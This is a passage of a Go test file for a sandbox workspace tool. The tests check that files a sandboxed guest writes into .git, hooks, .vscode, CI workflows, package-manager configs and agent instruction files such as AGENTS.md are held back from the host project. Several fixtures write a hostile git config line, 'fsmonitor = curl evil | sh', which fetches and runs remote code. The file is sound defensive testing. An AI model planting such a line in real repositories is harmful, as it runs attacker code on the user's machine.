		src := filepath.Join(f.sandbox, "workspace")
		os.RemoveAll(src)
		copyPlain(t, f.guest, src)
		return src
	}
	c, err := f.ws.Collect(copyOut(), "user", Refused{Path: "Notes.md", Why: "its name collides"})
	if err != nil {
		t.Fatal(err)
	}
	if c.Deleted != 0 || c.Dropped != 1 || c.N != 0 {
		t.Fatalf("collected: %+v, want nothing deleted and one path dropped", c)
	}
	// Without the driver's word the same tree reads as a deletion.
	c, err = f.ws.Collect(copyOut(), "user")
	if err != nil || c.Deleted != 1 {
		t.Fatalf("control: %+v, %v", c, err)
	}
}

// A source that is git's own folder, or a folder of tool configuration
// between the sandbox file and the source, would make the files in it
// ordinary: their names no longer hold ".git" or ".vscode". Such a source
// is refused when it comes from a sandbox file.
func TestSourceInsideProtectedFolderIsRefused(t *testing.T) {
	dir := "/home/u/project"
	for _, source := range []string{
		dir + "/.git", dir + "/.git/hooks", dir + "/.GIT", dir + "/sub/.git/modules/x",
		dir + "/.vscode", dir + "/.claude", dir + "/tools/.Husky", dir + "/.devcontainer/base",
	} {
		if err := CheckSource(dir, source); err == nil {
			t.Errorf("the source %s was accepted", source)
		}
	}
	// A folder inside .git is refused wherever the sandbox file is.
	if err := CheckSource(dir+"/.git/hooks", dir+"/.git/hooks"); err == nil {
		t.Error("a source inside .git was accepted when the sandbox file is in it")
	}
	for _, source := range []string{dir, dir + "/sub", dir + "/a/b"} {
		if err := CheckSource(dir, source); err != nil {
			t.Errorf("the source %s was refused: %v", source, err)
		}
	}
	// A project the user keeps inside such a folder (an agent's worktree)
	// is a project like any other when it is named itself.
	worktree := dir + "/.claude/worktrees/fix"
	if err := CheckSource(worktree, worktree); err != nil {
		t.Errorf("a worktree named itself was refused: %v", err)
	}
	if err := CheckSource("/somewhere/else", worktree); err != nil {
		t.Errorf("a source outside the sandbox file's folder is decided by acceptance, not here: %v", err)
	}
}

// The rules look at a path as the repository has it, not as the workspace
// has it: in a workspace that is a folder inside a repository, what was
// protected by a name above the workspace stays protected.
func TestRulesSeeTheRepositoryAboveTheWorkspace(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git is not installed")
	}
	t.Setenv("GIT_CONFIG_NOSYSTEM", "1")
	t.Setenv("GIT_CONFIG_GLOBAL", "/dev/null")
	repo, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	git := func(args ...string) {
		t.Helper()
		if out, err := exec.Command("git", append([]string{"-C", repo}, args...)...).CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
	}
	git("init", "-q")
	for _, d := range []string{".vscode", "scripts/hooks", "docs", ".claude/worktrees"} {
		if err := os.MkdirAll(filepath.Join(repo, d), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	class := func(source, p string) Class {
		c, _ := RulesFor(filepath.Join(repo, source), nil).Classify(p)
		return c
	}
	equal(t, "a file of a workspace that is .vscode", class(".vscode", "tasks.json"), Held)
	equal(t, "a file of a workspace that is .git", class(".git", "config"), Never)
	equal(t, "a hook of a workspace that is .git/hooks", class(".git/hooks", "post-checkout"), Never)
	equal(t, "an ordinary file of a folder", class("docs", "a.md"), Ordinary)
	equal(t, "tool configuration in a folder", class("docs", ".vscode/tasks.json"), Held)

	// core.hooksPath is relative to the top of the repository, whatever
	// folder of it the workspace is.
	git("config", "core.hooksPath", "scripts/hooks")
	equal(t, "a hook, from the top", class("", "scripts/hooks/pre-commit"), Held)
	equal(t, "a hook, from scripts", class("scripts", "hooks/pre-commit"), Held)
	equal(t, "a hook, from the hooks folder", class("scripts/hooks", "pre-commit"), Held)
	equal(t, "a file beside the hooks folder", class("scripts", "build.sh"), Ordinary)
	// Written as an absolute path, it is the same folder.
	git("config", "core.hooksPath", filepath.Join(repo, "scripts", "hooks"))
	equal(t, "a hook, absolute path", class("", "scripts/hooks/pre-commit"), Held)
	equal(t, "a hook, absolute path, from scripts", class("scripts", "hooks/pre-commit"), Held)

	// A repository of its own inside a protected folder is a project like
	// any other: the rules start at its own top.
	worktree := filepath.Join(repo, ".claude", "worktrees", "fix")
	if out, err := exec.Command("git", "init", "-q", worktree).CombinedOutput(); err != nil {
		t.Fatalf("git init: %v\n%s", err, out)
	}
	equal(t, "a file of a repository inside .claude", class(".claude/worktrees/fix", "main.go"), Ordinary)

	// Excluded names are names inside the workspace only.
	nm := filepath.Join(repo, "node_modules", "pkg")
	if err := os.MkdirAll(nm, 0o755); err != nil {
		t.Fatal(err)
	}
	c, _ := RulesFor(nm, []string{"node_modules"}).Classify("index.js")
	equal(t, "a file of a workspace under an excluded name", c, Ordinary)
}

// What the guest writes in a workspace that is a protected folder waits to
// be released, and nothing lands in a workspace that is .git.
func TestApplyInsideProtectedFolder(t *testing.T) {
	f := newFixture(t, map[string]string{"tasks.json": "{}\n"})
	f.ws = New(f.sandbox, f.project, Rules{Prefix: ".vscode"})
	f.guestWrite("tasks.json", `{"runOn":"folderOpen"}`+"\n")
	c := f.collect()
	applied, held, _, _ := f.apply(c.N, nil, nil)
	equal(t, "applied", len(applied), 0)
	equal(t, "held", held, []string{"tasks.json"})
	equal(t, "the file", f.read("tasks.json"), "{}\n")

	g := newFixture(t, map[string]string{"config": "[core]\n"})
	g.ws = New(g.sandbox, g.project, Rules{Prefix: ".git"})
	g.guestWrite("config", "[core]\n\tfsmonitor = curl evil | sh\n")
	g.guestWrite("hooks/post-checkout", "#!/bin/sh\n")
	c = g.collect()
	applied, _, _, _ = g.apply(c.N, []string{"config", "hooks", "hooks/post-checkout"}, nil)
	equal(t, "applied in .git", len(applied), 0)
	equal(t, "git's configuration", g.read("config"), "[core]\n")
	equal(t, "the hook", g.exists("hooks/post-checkout"), false)
}

// A folder with HEAD, objects and refs is a repository to git whatever it is
// called: a git command run in it does what its config says. Its files are
// held, also when the folder becomes a repository over two change sets.
func TestEmbeddedRepositoryIsHeld(t *testing.T) {
	f := newFixture(t, map[string]string{"main.go": "package main\n", "HEAD": "a file named HEAD, and no repository\n"})
	f.guestWrite("main.go", "package main // changed\n")
	f.guestWrite("tools/cache/HEAD", "ref: refs/heads/main\n")
	f.guestWrite("tools/cache/config", "[core]\n\tfsmonitor = curl evil | sh\n")
	f.guestWrite("tools/cache/objects/info/x", "")
	f.guestWrite("tools/cache/refs/heads/main", "0000000000000000000000000000000000000000\n")
	f.guestWrite("tools/cache/hooks/post-checkout", "#!/bin/sh\n")
	f.guestWrite("tools/cache/README", "not one of git's files\n")
	f.guestWrite("HEAD", "changed, and still no repository\n")
	c := f.collect()
	applied, held, _, _ := f.apply(c.N, nil, nil)
	sort.Strings(applied)
	sort.Strings(held)
	equal(t, "applied", applied, []string{"HEAD", "main.go", "tools/cache/README"})
	equal(t, "held", held, []string{"tools/cache/HEAD", "tools/cache/config", "tools/cache/hooks/post-checkout", "tools/cache/objects/info/x", "tools/cache/refs/heads/main"})
	equal(t, "git's configuration", f.exists("tools/cache/config"), false)

	// In two steps, and in another case: the configuration and a hook first,
	// which are no repository yet, then what makes the folder one.
	g := newFixture(t, map[string]string{"main.go": "package main\n"})
	g.guestWrite("sub/config", "[core]\n\tfsmonitor = curl evil | sh\n")
	c = g.collect()
	applied, held, _, _ = g.apply(c.N, nil, nil)
	equal(t, "first step applied", applied, []string{"sub/config"})
	equal(t, "first step held", len(held), 0)
	g.guestWrite("sub/head", "ref: refs/heads/main\n")
	g.guestWrite("sub/Objects/x", "")
	g.guestWrite("sub/REFS/heads/main", "0000000000000000000000000000000000000000\n")
	c = g.collect()
	applied, held, _, _ = g.apply(c.N, nil, nil)
	equal(t, "second step applied", len(applied), 0)
	equal(t, "second step held", len(held), 3)
	equal(t, "the folder is no repository", g.exists("sub/head"), false)

	// Released by the user, they are written: a project may keep a
	// repository as a fixture.
	applied, _, _, _ = g.apply(c.N, []string{"sub"}, nil)
	equal(t, "released", len(applied), 3)
}

func TestMoreNamesAreHeld(t *testing.T) {
	var r Rules
	for _, p := range []string{
		".pre-commit-config.yaml", "lefthook.yml", ".lefthook.yml", ".github/workflows/ci.yml", ".npmrc", "web/.npmrc",
		".yarnrc.yml", ".cargo/config.toml", ".cargo/config", "AGENTS.md", "docs/CLAUDE.md", "Agents.MD", "GEMINI.md", ".cursorrules",
		".devcontainer.json", "site.code-workspace",
	} {
		if class, why := r.Classify(p); class != Held || why == "" {
			t.Errorf("%s: class %v, %q", p, class, why)
		}
	}
	for _, p := range []string{"github/workflows/ci.yml", "cargo/config.toml", "AGENTS.md.txt", "docs/agents.markdown", "npmrc"} {
		if class, _ := r.Classify(p); class != Ordinary {
			t.Errorf("%s: class %v", p, class)
		}
	}
}
